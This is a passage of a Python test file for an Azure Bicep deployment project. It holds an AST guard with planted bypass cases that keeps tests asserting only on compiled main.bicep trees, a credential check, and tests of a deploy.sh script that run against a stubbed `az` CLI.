# --------------------------------------------------------------------------- tree-only guard
# What makes a module-file assertion impossible is structural: _build compiles main.bicep trees
# only (it refuses any other file, and a module renamed main.bicep is not subscription-scope), and
# the compile-only helper _diagnostics returns diagnostics, never a template. This guard is a
# backstop against MISTAKES, not a proof: it scans every test source under tests/ (all subfolders)
# for the ways around that structure that a test could plausibly take, and anything it cannot
# see (arbitrary string building, a test that hand-builds a fake main.bicep) stays a review item.

# Names that reach template files, the build helpers or the source readers. Only the pinned
# TEMPLATE_ACCESS scopes may use them; nothing anywhere may rebind them (or MAIN, _build, ROOT).
PROTECTED = frozenset({"INFRA", "TEMPLATES", "CONSTANTS", "_BUILD_DIR", "_compile", "_bicep_cmd", "_diagnostics",
                       "_source_closure", "_bicep_sources", "_strip_comments"})
NO_REBIND = PROTECTED | {"MAIN", "_build", "ROOT"}
# (file relative to tests/, top-level scope) allowed to touch templates directly. Pinned again in
# test_no_module_file_assertions_outside_the_tree: widening it takes two deliberate edits.
TEMPLATE_ACCESS = frozenset({
    ("test_infra.py", scope) for scope in (
        # definitions and the helpers that compile or read templates
        "INFRA", "CONSTANTS", "MAIN", "DEPLOY_SH", "TEMPLATES", "_BUILD_DIR", "_const", "_bicep_cmd", "_bicep_env",
        "_bicep_version", "_compile", "_build", "_diagnostics", "_source_closure", "_bicep_sources",
        # source checks (they read the source closure of a main.bicep they are given)
        "_check_no_suppression", "_check_region_literals", "_check_source_credentials", "_check_source_images",
        # template existence, compile-only, the refusal test and the Bicep version pin
        "test_templates_exist", "test_bicep_build_is_clean", "test_build_refuses_a_module_file",
        "test_bicep_cli_is_the_pinned_version",
        # mutation machinery: scratch copies, judged on the mutated tree
        "_NSG_CHILD_RULE", "_OWNER_ASSIGNMENT", "_PUBLIC_IP", "_SECOND_NSG", "_LIST_KEYS_OUTPUT",
        "_FEDERATED_CREDENTIAL", "_CREDENTIAL_VALUE_OUTPUT", "_OTHER_SUBNET_OUTPUT", "_INGRESS_APP", "_ACR_SCOPE_MAP",
        "_ACR_TOKEN", "_DNS_EXTRA_RECORD", "_NSG_OUTBOUND_RULE", "MUTATIONS", "_mutate_infra",
        "test_tree_contract_rejects_mutation", "test_tree_contract_accepts_unmutated_scratch_copy",
        "test_gateway_static_ip_guard_evaluates_offline",
        # the gate's protected path, and this guard with its planted examples
        "test_gate_protects_infra", "PROTECTED", "NO_REBIND", "TEMPLATE_ACCESS", "_TEMPLATE_LITERAL",
        "_LISTING_CALLS", "_guard_findings", "test_no_module_file_assertions_outside_the_tree", "_PLANTED",
    )
})
# Every name the guard exempts is itself protected against rebinding (`X = Y = ...`, a second
# definition, `global X`), so an exemption cannot be borrowed by another binding.
REBIND_GUARDED = NO_REBIND | {scope for _, scope in TEMPLATE_ACCESS}
# Directory listings (glob/rglob/iterdir/os.walk/os.scandir/os.listdir) find template files by
# shape rather than by name, so they are allowed only in TEMPLATE_ACCESS scopes and here.
LISTING_ACCESS = frozenset({("test_egress.py", "test_runner_without_evidence_writes_nothing")})
_LISTING_CALLS = frozenset({"glob", "iglob", "rglob", "iterdir", "walk", "scandir", "listdir"})
_TEMPLATE_LITERAL = re.compile(r"(?<!\w)bicep|(?:^|[/\\])(?:infra|modules)(?:[/\\]|$)", re.I)
_BICEP_SOURCE_LITERAL = re.compile(r"\b[a-z][A-Za-z]*:\s+(?:true|false|'[^'\n]*')")
_NAMES_PROTECTED = re.compile(r"\b(?:" + "|".join(sorted(NO_REBIND)) + r")\b")


def _fold(node: ast.AST) -> str | None:
    """The string value of a literal, a `+` of literals, an f-string ({} for each field), a
    `sep.join([...])`, `fmt.format(...)` or `fmt % (...)` of literals; None for anything else."""
    if isinstance(node, ast.Constant) and isinstance(node.value, str):
        return node.value
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Add):
        left, right = _fold(node.left), _fold(node.right)
        return None if left is None or right is None else left + right
    if isinstance(node, ast.JoinedStr):
        return "".join(v.value if isinstance(v, ast.Constant) else "{}" for v in node.values)
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Mod):
        fmt = _fold(node.left)
        items = node.right.elts if isinstance(node.right, ast.Tuple) else [node.right]
        parts = [_fold(e) for e in items]
        if fmt is None or None in parts:
            return None
        try:
            return fmt % tuple(parts)
        except (TypeError, ValueError):
            return None
    if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute) and node.func.attr in ("join", "format"):
        base = _fold(node.func.value)
        if base is None or node.keywords:
            return None
        if node.func.attr == "join":
            if len(node.args) != 1 or not isinstance(node.args[0], (ast.List, ast.Tuple)):
                return None
            parts = [_fold(e) for e in node.args[0].elts]
            return None if None in parts else base.join(parts)
        parts = [_fold(a) for a in node.args]
        if None in parts:
            return None
        try:
            return base.format(*parts)
        except (IndexError, KeyError, ValueError):
            return None
    return None


def _guard_findings(tests_root: Path) -> list[str]:
    """Every place under `tests_root` that reaches a template other than through a main.bicep tree."""
    findings: list[str] = []
    for path in sorted(tests_root.rglob("*.py")):
        rel = path.relative_to(tests_root).as_posix()
        tree = ast.parse(path.read_text())
        docstrings = {id(n.body[0].value) for n in ast.walk(tree)
                      if isinstance(n, (ast.Module, ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef))
                      and n.body and isinstance(n.body[0], ast.Expr) and isinstance(n.body[0].value, ast.Constant)}
        called = {id(n.func) for n in ast.walk(tree) if isinstance(n, ast.Call)}
        # A _build inside `with pytest.raises(ValueError)` is a refusal test: it can only pass if
        # _build refuses, so no template ever comes back from it.
        refusals = {id(inner) for w in ast.walk(tree) if isinstance(w, ast.With)
                    and any(ast.unparse(i.context_expr).startswith("pytest.raises(ValueError") for i in w.items)
                    for inner in ast.walk(w)}
        bound: dict[str, int] = {}
        for stmt in tree.body:
            # A top-level def or a plain `NAME = ...` is its own scope. A chained or multi-target
            # assignment (`A = B = ...`) is pinned only if EVERY target is.
            top_targets = stmt.targets if isinstance(stmt, ast.Assign) else (
                [stmt.target] if isinstance(stmt, ast.AnnAssign) else [])
            if isinstance(stmt, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
                names = [stmt.name]
                if stmt.name in REBIND_GUARDED:
                    bound[stmt.name] = bound.get(stmt.name, 0) + 1
            elif top_targets and all(isinstance(t, ast.Name) for t in top_targets):
                names = [t.id for t in top_targets]
            else:
                names = ["<module>"]
            scope = "=".join(names)
            pinned = all((rel, n) in TEMPLATE_ACCESS for n in names)
            may_list = pinned or (rel, scope) in LISTING_ACCESS
            seen: set[tuple[int, str]] = set()

            def flag(node: ast.AST, why: str) -> None:
                key = (getattr(node, "lineno", 0), why)
                if key not in seen:
                    seen.add(key)
                    findings.append(f"{rel}: {scope}:{key[0]}: {why}")

            for node in ast.walk(stmt):
                if isinstance(node, ast.Call) and isinstance(node.func, ast.Name) and node.func.id == "_build":
                    arg = node.args[0] if node.args else None
                    if id(node) not in refusals and not ((isinstance(arg, ast.Name) and arg.id == "MAIN") or (
                            isinstance(arg, ast.BinOp) and isinstance(arg.op, ast.Div)
                            and _fold(arg.right) == "main.bicep")):
                        flag(node, f"_build({ast.unparse(arg) if arg else ''}) is not a main.bicep tree")
                elif isinstance(node, ast.Call) and isinstance(node.func, ast.Name) and node.func.id in (
                        "globals", "vars", "locals", "__import__") and not pinned:
                    flag(node, f"calls {node.func.id}()")
                elif isinstance(node, ast.Call) and not may_list and (
                        (isinstance(node.func, ast.Attribute) and node.func.attr in _LISTING_CALLS)
                        or (isinstance(node.func, ast.Name) and node.func.id in _LISTING_CALLS)):
                    flag(node, f"lists files with {ast.unparse(node.func)}()")
                elif isinstance(node, ast.Name):
                    if isinstance(node.ctx, (ast.Store, ast.Del)) and node.id in REBIND_GUARDED:
                        if any(node is target for target in top_targets):
                            bound[node.id] = bound.get(node.id, 0) + 1
                        else:
                            flag(node, f"rebinds {node.id}")
                    elif node.id in PROTECTED and not pinned:
                        flag(node, f"uses {node.id} outside the pinned template-access scopes")
                    elif node.id == "_build" and id(node) not in called:
                        flag(node, "indirect use of _build")
                elif isinstance(node, (ast.Global, ast.Nonlocal)) and set(node.names) & REBIND_GUARDED:
                    flag(node, f"rebinds {sorted(set(node.names) & REBIND_GUARDED)}")
                elif isinstance(node, ast.arg) and node.arg in REBIND_GUARDED:
                    flag(node, f"shadows {node.arg}")
                elif isinstance(node, ast.Attribute) and node.attr in NO_REBIND and not pinned:
                    flag(node, f"reaches .{node.attr} by attribute")
                elif isinstance(node, (ast.Import, ast.ImportFrom)):
                    modules = [a.name for a in node.names] if isinstance(node, ast.Import) else [node.module or ""]
                    names = {a.name for a in node.names} if isinstance(node, ast.ImportFrom) else set()
                    if any(m.split(".")[-1] == "test_infra" for m in modules) or names & NO_REBIND:
                        flag(node, "imports from test_infra")
                if isinstance(node, (ast.Constant, ast.BinOp, ast.JoinedStr, ast.Call)) and id(node) not in docstrings:
                    text = _fold(node)
                    if text is None or pinned:
                        continue
                    if _TEMPLATE_LITERAL.search(text) and text != "main.bicep":
                        flag(node, f"names a template path {text!r}")
                    if _BICEP_SOURCE_LITERAL.search(text):
                        flag(node, f"asserts on Bicep source text {text!r}")
                    if _NAMES_PROTECTED.search(text):
                        flag(node, f"names a protected helper {text!r}")
        for name, count in bound.items():
            if rel != "test_infra.py":
                findings.append(f"{rel}: <module>: defines {name} outside test_infra.py")
            elif count > 1:
                findings.append(f"{rel}: <module>: rebinds {name} ({count} definitions)")
    return findings


def test_no_module_file_assertions_outside_the_tree():
    """Meta-test (a guard against mistakes, not a proof): no test reaches a template other than
    through the tree a main.bicep deploys. The pinned exceptions are reviewed one by one."""
    expected = {
        "INFRA", "CONSTANTS", "MAIN", "DEPLOY_SH", "TEMPLATES", "_BUILD_DIR", "_const", "_bicep_cmd", "_bicep_env",
        "_bicep_version", "_compile", "_build", "_diagnostics", "_source_closure", "_bicep_sources",
        "_check_no_suppression", "_check_region_literals", "_check_source_credentials", "_check_source_images",
        "test_templates_exist",
        "test_bicep_build_is_clean", "test_build_refuses_a_module_file", "test_bicep_cli_is_the_pinned_version", "_NSG_CHILD_RULE", "_OWNER_ASSIGNMENT", "_PUBLIC_IP", "_SECOND_NSG",
        "_LIST_KEYS_OUTPUT", "_FEDERATED_CREDENTIAL", "_CREDENTIAL_VALUE_OUTPUT", "_OTHER_SUBNET_OUTPUT",
        "_INGRESS_APP", "_ACR_SCOPE_MAP", "_ACR_TOKEN", "_DNS_EXTRA_RECORD", "_NSG_OUTBOUND_RULE", "MUTATIONS", "_mutate_infra", "test_tree_contract_rejects_mutation",
        "test_tree_contract_accepts_unmutated_scratch_copy", "test_gateway_static_ip_guard_evaluates_offline",
        "test_gate_protects_infra", "PROTECTED", "NO_REBIND",
        "TEMPLATE_ACCESS", "_TEMPLATE_LITERAL", "_LISTING_CALLS", "_guard_findings",
        "test_no_module_file_assertions_outside_the_tree", "_PLANTED",
    }
    assert TEMPLATE_ACCESS == {("test_infra.py", s) for s in expected}, (
        f"template-access exceptions changed: {sorted(TEMPLATE_ACCESS ^ {('test_infra.py', s) for s in expected})}")
    assert LISTING_ACCESS == {("test_egress.py", "test_runner_without_evidence_writes_nothing")}, (
        f"listing exceptions changed: {sorted(LISTING_ACCESS)}")
    findings = _guard_findings(Path(__file__).parent)
    assert not findings, "template access outside the deployed tree:\n" + "\n".join(findings)


# One planted way around the structure per entry: {file under tests/: source}, finding regex.
_PLANTED = {
    "build-module-file": (
        {"test_infra.py": 'def test_p():\n    tpl, _ = _build(INFRA / "modules" / "acr.bicep")\n'},
        r"test_p:2: _build\(INFRA / 'modules' / 'acr.bicep'\) is not a main.bicep tree"),
    "subfolder-test-reads-module": (
        {"sub/test_planted.py": "from pathlib import Path\n\n\ndef test_p():\n"
                                "    src = (Path(__file__).parents[2] / 'infra' / 'modules' / 'acr.bicep').read_text()\n"
                                "    assert 'adminUserEnabled: false' in src\n"},
        r"^sub/test_planted.py: test_p:5: names a template path 'infra'"),
    "templates-loop-read-text": (
        {"test_infra.py": "def test_p():\n    for t in TEMPLATES:\n        assert t.read_text()\n"},
        r"test_p:2: uses TEMPLATES outside the pinned template-access scopes"),
    "underscore-reuse-in-compile-only-test": (
        {"test_infra.py": "def test_bicep_build_is_clean(template):\n    _, d = _build(template)\n"
                          "    assert _resources(_)\n"},
        r"test_bicep_build_is_clean:2: _build\(template\) is not a main.bicep tree"),
    "build-dir-glob": (
        {"test_infra.py": "def test_p():\n    for f in _BUILD_DIR.glob('*.json'):\n        assert json.loads(f.read_text())\n"},
        r"test_p:2: uses _BUILD_DIR outside"),
    "subprocess-split-path": (
        {"test_infra.py": "def test_p(p):\n    exe = str(Path.home() / '.azure' / 'bin' / ('bi' + 'cep'))\n"
                          "    subprocess.run([exe, 'build', str(p), '--stdout'])\n"},
        r"test_p:2: names a template path 'bicep'"),
    "globals-indirection": (
        {"test_infra.py": "def test_p(p):\n    build = globals()['_build']\n    tpl, _ = build(p)\n"},
        r"test_p:2: calls globals\(\)"),
    "getattr-split-name": (
        {"test_infra.py": "import sys\n\n\ndef test_p(p):\n    build = getattr(sys.modules[__name__], '_bu' + 'ild')\n"},
        r"test_p:5: names a protected helper '_build'"),
    "copy-module-to-main-bicep": (
        {"test_infra.py": "def test_p(tmp_path):\n    shutil.copy(INFRA / 'modules' / 'acr.bicep', tmp_path / 'main.bicep')\n"
                          "    tpl, _ = _build(tmp_path / 'main.bicep')\n"},
        r"test_p:2: uses INFRA outside"),
    "templates-rebinding": (
        {"test_infra.py": "TEMPLATES = sorted(INFRA.rglob('*.bicep'))\nTEMPLATES = [INFRA / 'modules' / 'acr.bicep']\n"},
        r"<module>: rebinds TEMPLATES \(2 definitions\)"),
    "main-rebinding-in-function": (
        {"test_infra.py": "def test_p():\n    global MAIN\n    MAIN = ROOT / 'x'\n"},
        r"test_p:2: rebinds \['MAIN'\]"),
    "rglob-template-glob": (
        {"test_infra.py": "def test_p():\n    assert all(p.read_text() for p in ROOT.rglob('*.bicep'))\n"},
        r"test_p:2: names a template path '\*\.bicep'"),
    "os-walk-suffix-filter": (
        {"test_infra.py": "def test_p():\n    for d, _, fs in os.walk(ROOT):\n        for f in fs:\n"
                          "            if f.endswith('.bi' 'cep'):\n                assert open(os.path.join(d, f)).read()\n"},
        r"test_p:4: names a template path '\.bicep'"),
    "own-build-helper-in-other-file": (
        {"sub/test_z.py": "def _build(p):\n    return p\n"},
        r"^sub/test_z.py: <module>: defines _build outside test_infra.py"),
    "glob-by-shape-in-subfolder": (
        {"sub/test_g.py": "import re\nfrom pathlib import Path\n\n\ndef test_p():\n"
                          "    for p in Path(__file__).parents[1].glob('*/*/acr.*'):\n"
                          "        assert re.search('adminUserEnabled', p.read_text())\n"},
        r"^sub/test_g.py: test_p:6: lists files with Path\(__file__\).parents\[1\].glob\(\)"),
    "walk-imported-by-name": (
        {"sub/test_w.py": "from os import walk\n\n\ndef test_p():\n    assert list(walk('.'))\n"},
        r"^sub/test_w.py: test_p:5: lists files with walk\(\)"),
    "join-split-bicep": (
        {"test_infra.py": "def test_p(p):\n    subprocess.run([''.join(['bi', 'cep']), 'build', str(p), '--stdout'])\n"},
        r"test_p:2: names a template path 'bicep'"),
    "format-split-bicep": (
        {"test_infra.py": "def test_p(p):\n    subprocess.run(['{}{}'.format('bi', 'cep'), 'build', str(p)])\n"},
        r"test_p:2: names a template path 'bicep'"),
    "percent-split-bicep": (
        {"test_infra.py": "def test_p(p):\n    subprocess.run(['%s%s' % ('bi', 'cep'), 'build', str(p)])\n"},
        r"test_p:2: names a template path 'bicep'"),
    "chained-assignment-borrows-exemption": (
        {"test_infra.py": "MUTATIONS = ACR_SRC = INFRA / 'modules' / 'acr.bicep'\n"},
        r"MUTATIONS=ACR_SRC:1: uses INFRA outside"),
    "pinned-name-rebinding": (
        {"test_infra.py": "_PUBLIC_IP = ''\n\n\ndef test_p():\n    global _PUBLIC_IP\n    _PUBLIC_IP = ''\n"},
        r"test_p:5: rebinds \['_PUBLIC_IP'\]"),
    "pinned-name-second-definition": (
        {"test_infra.py": "MUTATIONS = {}\nMUTATIONS = {}\n"},
        r"<module>: rebinds MUTATIONS \(2 definitions\)"),
    "import-from-other-file": (
        {"sub/test_x.py": "from test_infra import _build\n\n\ndef test_p(p):\n    _build(p)\n"},
        r"^sub/test_x.py: <module>:1: imports from test_infra"),
    "module-attribute-access": (
        {"sub/test_y.py": "import test_infra\n\n\ndef test_p():\n    test_infra._build(test_infra.MAIN)\n"},
        r"^sub/test_y.py: test_p:5: reaches \._build by attribute"),
    "monkeypatch-main": (
        {"test_infra.py": "def test_p(monkeypatch):\n    monkeypatch.setattr(sys.modules[__name__], 'MAIN', ROOT / 'x')\n"},
        r"test_p:2: names a protected helper 'MAIN'"),
    "strip-comments-source-lint": (
        {"test_infra.py": "def test_p(p):\n    assert _strip_comments(p.read_text())\n"},
        r"test_p:2: uses _strip_comments outside"),
    "direct-bicep-run": (
        {"test_infra.py": "def test_p(p):\n    subprocess.run([*_bicep_cmd(), str(p)])\n"},
        r"test_p:2: uses _bicep_cmd outside"),
    "bicep-source-text-from-anywhere": (
        {"test_infra.py": "def test_p(text):\n    assert 'disableLocalAuth: true' in text\n"},
        r"test_p:2: asserts on Bicep source text"),
}


@pytest.mark.parametrize("case", sorted(_PLANTED))
def test_tree_only_guard_flags_planted_module_assertion(case, tmp_path):
    """The meta-test bites: each planted way around the structure is reported."""
    files, message = _PLANTED[case]
    for rel, source in files.items():
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_text(source)
    findings = _guard_findings(tmp_path)
    assert any(re.search(message, f) for f in findings), findings


# --------------------------------------------------------------------------- credentials


def test_no_stored_credentials_in_sources():
    """A source lint over main's source closure (defense in depth); the deployed tree's
    credential contract is _check_credentials."""
    _check_source_credentials(MAIN)


def test_no_stored_credentials_in_compiled_templates():
    tpl, _ = _build(MAIN)
    _check_credentials(tpl)


# --------------------------------------------------------------------------- operator script + gate

_AZ_STUB = r"""#!/usr/bin/env bash
# Test stub for `az`: records argv (fields separated by \x1f) and returns canned output.
# argv is captured first so logging cannot consume it before the `case` below.
args=("$@")
{ printf '%s' "${args[0]-}"; for a in "${args[@]:1}"; do printf '\x1f%s' "$a"; done; printf '\n'; } >> "$AZ_STUB_LOG"
case "${args[*]}" in
  "account show"*) printf 'stub-subscription\tstub-user\n' ;;
  # WI#27: the EncryptionAtHost feature state (default Registered); AZ_STUB_FEATURE_ERROR fails the call.
  "feature show"*)
    if [[ -n "${AZ_STUB_FEATURE_ERROR:-}" ]]; then echo "ERROR: $AZ_STUB_FEATURE_ERROR" >&2; exit 1; fi
    printf '%s\n' "${AZ_STUB_FEATURE_STATE-Registered}" ;;
  "deployment sub what-if"*) echo "Resource changes: (stub what-if)" ;;
  "deployment sub create"*)
    if [[ -n "${AZ_STUB_CREATE_ERROR:-}" ]]; then echo "ERROR: $AZ_STUB_CREATE_ERROR" >&2; exit 1; fi ;;
  # The read-back after create: the recorded deployment's state (default Succeeded; empty =
  # no record, as after a declined prompt). AZ_STUB_DEPLOYMENTS_ERROR makes the call fail.
  "deployment sub list"*)
    if [[ -n "${AZ_STUB_DEPLOYMENTS_ERROR:-}" ]]; then echo "ERROR: $AZ_STUB_DEPLOYMENTS_ERROR" >&2; exit 1; fi
    printf '%s\n' "${AZ_STUB_DEPLOYMENT_STATE-Succeeded}" ;;
  # WI#27 fix round 1 (R9): the push host VM lookup. Deployed = AZ_STUB_VM_KEY set (its SSH public
  # key); AZ_STUB_VM_COUNT overrides the count, AZ_STUB_VM_SHOW_ERROR fails the show. Matched
  # before the generic resource calls below.
  "resource list"*"Microsoft.Compute/virtualMachines"*)
    if [[ -n "${AZ_STUB_VM_KEY:-}" ]]; then default=1; else default=0; fi
    printf '%s\n' "${AZ_STUB_VM_COUNT-$default}" ;;
  "resource show"*"Microsoft.Compute/virtualMachines"*)
    if [[ -n "${AZ_STUB_VM_SHOW_ERROR:-}" ]]; then echo "ERROR: $AZ_STUB_VM_SHOW_ERROR" >&2; exit 1; fi
    printf '%s\n' "${AZ_STUB_VM_KEY:-}" ;;
  # The gateway environment lookup. Deployed = AZ_STUB_GATEWAY_STATIC_IP set (group exists,
  # one environment, that static IP); otherwise no resource group. AZ_STUB_GROUP_EXISTS,
  # AZ_STUB_ENV_COUNT and AZ_STUB_SHOW_OUTPUT override the answers; AZ_STUB_<GROUP|LIST|SHOW>_ERROR
  # makes that call fail with the given text on stderr.
  "group exists"*)
    if [[ -n "${AZ_STUB_GROUP_ERROR:-}" ]]; then echo "ERROR: $AZ_STUB_GROUP_ERROR" >&2; exit 1; fi
    if [[ -n "${AZ_STUB_GATEWAY_STATIC_IP:-}" ]]; then default=true; else default=false; fi
    printf '%s\n' "${AZ_STUB_GROUP_EXISTS-$default}" ;;
  "resource list"*)
    if [[ -n "${AZ_STUB_LIST_ERROR:-}" ]]; then echo "ERROR: $AZ_STUB_LIST_ERROR" >&2; exit 1; fi
    if [[ -n "${AZ_STUB_GATEWAY_STATIC_IP:-}" ]]; then default=1; else default=0; fi
    printf '%s\n' "${AZ_STUB_ENV_COUNT-$default}" ;;
  "resource show"*)
    if [[ -n "${AZ_STUB_SHOW_ERROR:-}" ]]; then echo "ERROR: $AZ_STUB_SHOW_ERROR" >&2; exit 1; fi
    printf '%s\n' "${AZ_STUB_SHOW_OUTPUT-${AZ_STUB_GATEWAY_STATIC_IP:-}}" ;;
esac
exit 0
"""


def _run_deploy(tmp_path: Path, *args: str, env_extra: dict[str, str] | None = None
                ) -> tuple[subprocess.CompletedProcess, list[list[str]]]:
    """Run infra/deploy.sh with a stub `az` first (and only) on PATH; return its az calls. The push
    host's SSH public key defaults to the placeholder (env_extra may override or blank it)."""
    bindir = tmp_path / "bin"
    bindir.mkdir(exist_ok=True)
    stub = bindir / "az"
    stub.write_text(_AZ_STUB)
    stub.chmod(0o755)
    log = tmp_path / "az-calls.log"
    log.write_text("")
    env = {"PATH": f"{bindir}:/usr/bin:/bin", "AZ_STUB_LOG": str(log), "HOME": str(tmp_path),
           "FAP_POC_PUSH_HOST_SSH_PUBLIC_KEY": PLACEHOLDER_SSH_PUBLIC_KEY, **(env_extra or {})}
    proc = subprocess.run(["bash", str(DEPLOY_SH), *args], capture_output=True, text=True,
                          env=env, stdin=subprocess.DEVNULL, timeout=60)
    calls = [line.split("\x1f") for line in log.read_text().splitlines()]
    return proc, calls


def _is(call: list[str], *prefix: str) -> bool:
    return call[:len(prefix)] == list(prefix)


def _params(call: list[str]) -> list[str]:
    """The values of a call's one --parameters list (up to the next --option)."""
    assert call.count("--parameters") == 1, call
    rest = call[call.index("--parameters") + 1:]
    return rest[:next((i for i, a in enumerate(rest) if a.startswith("--")), len(rest))]


def test_deploy_script_is_executable_and_parses():
    assert os.access(DEPLOY_SH, os.X_OK), "deploy.sh must be executable"
    syntax = subprocess.run(["bash", "-n", str(DEPLOY_SH)], capture_output=True, text=True)
    assert syntax.returncode == 0, syntax.stderr
    assert "set -euo pipefail" in DEPLOY_SH.read_text()
    assert "az group delete -n rg-fap-agent-poc" in DEPLOY_SH.read_text(), "teardown command documented"


def test_deploy_script_defaults_to_dry_run(tmp_path):
    """No arguments: what-if only; `deployment sub create` is never called."""
    proc, calls = _run_deploy(tmp_path)
    assert proc.returncode == 0, proc.stderr
    assert "dry run only; nothing was created" in proc.stdout
    # The stub's canned answers reached the script (so the stub's `case` really matches).
    assert "(stub-subscription\tstub-user)" in proc.stdout, proc.stdout
    assert "Resource changes: (stub what-if)" in proc.stdout, proc.stdout
    assert [c[:3] for c in calls if c[0] == "deployment"] == [["deployment", "sub", "what-if"]], calls
    assert not any(_is(c, "deployment", "sub", "create") for c in calls), calls
    _assert_no_side_effect_calls(calls)


def _opts(call: list[str]) -> dict[str, str]:
    return {k: call[i + 1] for i, k in enumerate(call[:-1]) if k.startswith("--")}


def test_deploy_script_apply_confirms_with_what_if(tmp_path):
    proc, calls = _run_deploy(tmp_path, "--apply")
    assert proc.returncode == 0, proc.stderr
    deploys = [c for c in calls if c[0] == "deployment"]
    assert [c[:3] for c in deploys] == [["deployment", "sub", "what-if"],
                                        ["deployment", "sub", "create"],
                                        ["deployment", "sub", "list"]], calls
    create, readback = deploys[1], deploys[2]
    assert "--confirm-with-what-if" in create, create
    # what-if and create target the same deployment, template, region and subscription.
    for key in ("--subscription", "--location", "--name", "--template-file"):
        assert _opts(deploys[0])[key] == _opts(create)[key], key
    assert _opts(create)["--location"] == _const("location")
    assert _opts(create)["--template-file"] == str(MAIN)
    # The read-back asks for exactly that deployment's recorded state, in the same subscription.
    assert _opts(readback)["--subscription"] == _opts(create)["--subscription"], readback
    assert _opts(readback)["--query"] == (
        f"[?name=='{_opts(create)['--name']}'].properties.provisioningState"), readback
    assert f"deployed ({_opts(create)['--name']}: Succeeded)." in proc.stdout, proc.stdout
    assert "az group delete -n rg-fap-agent-poc" in proc.stdout, proc.stdout
    _assert_no_side_effect_calls(calls)


def test_deploy_script_declined_prompt_does_not_claim_a_deployment(tmp_path):
    """WI#16: a declined --confirm-with-what-if prompt exits 0 with nothing created. The script
    reads the deployment record back and, finding none, says so instead of "deployed"."""
    proc, calls = _run_deploy(tmp_path, "--apply", env_extra={"AZ_STUB_DEPLOYMENT_STATE": ""})
    assert proc.returncode == 0, proc.stderr
    assert "was recorded: the prompt was declined, nothing was created" in proc.stdout, proc.stdout
    assert "deployed (" not in proc.stdout and "Teardown" not in proc.stdout, proc.stdout
    assert any(_is(c, "deployment", "sub", "list") for c in calls), calls
    _assert_no_side_effect_calls(calls)


@pytest.mark.parametrize("env_extra, message", [
    ({"AZ_STUB_DEPLOYMENT_STATE": "Failed"}, "reports state 'Failed'; it may have created"),
    ({"AZ_STUB_DEPLOYMENT_STATE": "Succeeded\nSucceeded"}, "it may have created"),
    ({"AZ_STUB_DEPLOYMENTS_ERROR": "(AuthorizationFailed) stub"}, "could not read back deployment"),
], ids=["state-failed", "two-records", "read-back-error"])
def test_deploy_script_unconfirmed_deployment_exits_1_with_the_teardown(tmp_path, env_extra, message):
    """Anything but exactly one Succeeded record (or no record) is not reported as deployed:
    exit 1 with both teardown commands on stderr."""
    proc, calls = _run_deploy(tmp_path, "--apply", env_extra=env_extra)
    assert proc.returncode == 1, proc.stdout
    assert message in proc.stderr, proc.stderr
    assert "deployed (" not in proc.stdout, proc.stdout
    assert "az group delete -n rg-fap-agent-poc" in proc.stderr, proc.stderr
    assert "flow-log delete --location swedencentral --name fl-fap-aca-sandbox" in proc.stderr, proc.stderr
    _assert_no_side_effect_calls(calls)


def test_deploy_script_failed_apply_prints_the_teardown(tmp_path):
    """WI#16: a failed deployment can leave the firewall running (about USD 290 a month), so a
    failed --apply exits non-zero and prints both teardown commands, the flow log's included."""
    proc, calls = _run_deploy(tmp_path, "--apply", env_extra={"AZ_STUB_CREATE_ERROR": "(DeploymentFailed) stub"})
    assert proc.returncode == 1, proc.stdout
    assert "deployment failed or was aborted; it may have created" in proc.stderr, proc.stderr
    assert "Azure Firewall Basic" in proc.stderr, proc.stderr
    assert not any(_is(c, "deployment", "sub", "list") for c in calls), calls
    assert "az group delete -n rg-fap-agent-poc" in proc.stderr, proc.stderr
    assert "flow-log delete --location swedencentral --name fl-fap-aca-sandbox" in proc.stderr, proc.stderr
    assert any(_is(c, "deployment", "sub", "create") for c in calls), calls
    _assert_no_side_effect_calls(calls)


def test_deploy_script_help_shows_the_second_pass_variable(tmp_path):
    proc, calls = _run_deploy(tmp_path, "--help")
    assert proc.returncode == 0 and calls == [], (proc.stderr, calls)
    assert "FAP_POC_GATEWAY_STATIC_IP=<ip>" in proc.stdout and "--apply" in proc.stdout, proc.stdout


def _lookups(calls: list[list[str]]) -> list[list[str]]:
    """The read-only lookup calls (gateway environment and, since WI#27 fix round 1, the push host
    VM), as (verb, subverb[, the VM type]) prefixes."""
    return [c[:2] + (["vm"] if "Microsoft.Compute/virtualMachines" in c else [])
            for c in calls if c[0] in ("group", "resource")]


def test_deploy_script_first_pass_without_a_resource_group(tmp_path):
    """No resource group (group exists = false), variable unset: a first pass with the template
    defaults (gateway rules on the subnet); nothing else is looked up."""
    proc, calls = _run_deploy(tmp_path, "--apply")
    assert proc.returncode == 0, proc.stderr
    for call in (c for c in calls if c[0] == "deployment" and c[2] in ("what-if", "create")):
        assert _params(call) == [f"pushHostSshPublicKey={PLACEHOLDER_SSH_PUBLIC_KEY}"], call
    assert "first pass" in proc.stdout, proc.stdout
    assert _lookups(calls) == [["group", "exists"]], calls
    _assert_no_side_effect_calls(calls)


def test_deploy_script_first_pass_with_the_resource_group_but_no_environment(tmp_path):
    """The resource group exists without the gateway environment (count 0): a first pass; the
    environment is listed by its name from main.bicep and never shown."""
    proc, calls = _run_deploy(tmp_path, "--apply", env_extra={"AZ_STUB_GROUP_EXISTS": "true", "AZ_STUB_ENV_COUNT": "0"})
    assert proc.returncode == 0, proc.stderr
    assert not any(a.startswith("gatewayStaticIp=") for c in calls for a in c), calls
    assert "first pass" in proc.stdout, proc.stdout
    assert _lookups(calls) == [["group", "exists"], ["resource", "list"], ["resource", "list", "vm"]], calls
    (listing, vm_listing) = [c for c in calls if _is(c, "resource", "list")]
    assert "length([?name=='cae-fap-agent-poc'])" in listing, listing
    assert "length([?name=='vm-fap-push'])" in vm_listing, vm_listing
    _assert_no_side_effect_calls(calls)


def test_deploy_script_reads_the_deployed_static_ip_only_when_the_environment_exists(tmp_path):
    proc, calls = _run_deploy(tmp_path, env_extra={"AZ_STUB_GATEWAY_STATIC_IP": "10.40.0.200",
                                                   "FAP_POC_GATEWAY_STATIC_IP": "10.40.0.200"})
    assert proc.returncode == 0, proc.stderr
    assert _lookups(calls) == [["group", "exists"], ["resource", "list"], ["resource", "show"],
